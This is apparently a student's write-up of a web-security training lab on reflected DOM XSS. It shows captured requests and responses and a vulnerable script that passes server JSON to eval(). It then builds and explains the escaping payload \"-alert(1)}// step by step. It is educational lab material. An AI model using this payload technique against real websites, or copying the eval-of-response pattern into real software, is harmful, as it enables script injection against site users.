## Lab 12 : Reflected DOM XSS

Captured request by searching a string .

#### 📤 Request
```http
GET /search-results?search=hello123 HTTP/2
Host: 0a9900b704d287fa80e81720009100f0.web-security-academy.net
Cookie: session=REDACTED
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: https://0a9900b704d287fa80e81720009100f0.web-security-academy.net/?search=test%22quote
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
```

#### 📤 Response
```json
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 38

{"results":[],"searchTerm":"hello123"}
```

Found `searchResults.js` file and the vulnerability exists in `eval` .
The server sends back JSON (`{"results":[],"searchTerm":"hello123"}`), and the correct way to turn that into a JS object is `JSON.parse(this.responseText)` — which only ever produces data, never executes code, no matter what's inside the string. Instead, this builds a string (`"var searchResultsObj = " + responseText`) and feeds the whole thing to `eval()`, which runs it as literal JavaScript, not as data. So the sink here is `eval()`, and the source is whatever the server reflects into searchTerm.

```js
function search(path) {
    var xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (this.readyState == 4 && this.status == 200) {
            eval('var searchResultsObj = ' + this.responseText);
            displaySearchResults(searchResultsObj);
        }
    };
    [...Remaining are omitted...]
```

Now tested another string using a quotation in between a search, like `test"quote` , captured the request .

#### 📤 Request
```http
GET /search-results?search=test%22quote HTTP/2
[...Remaining are omitted...]
```

Here we can see `"` --> `\"` .
#### 📤 Response
```json
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 41

{"results":[],"searchTerm":"test\"quote"}
```

So here we'll use payload as `\"-alert(1)}//` .
- The first `\` is for closing the backslash .
- `"` is for closing the starting quotation as `""`.
- Then using `-` operator to just do blank operation on a string .
- `}` for closing the json response as after it we are blocking the next `"` with `//` .

The below request got URL-encoded .

#### 📤 Request
```http
GET /search-results?search=%5C%22-alert%281%29%7D%2F%2F HTTP/2
[...Remaining are omitted...]
```

#### 📤 Response
```json
[...Remaining are omitted...]
{"results":[],"searchTerm":"\\"-alert(1)}//"}
```

<img width="1920" height="850" alt="final-req-res" src="https://github.com/user-attachments/assets/f47f156e-b11f-4d16-8d34-cf9166e78c30" />
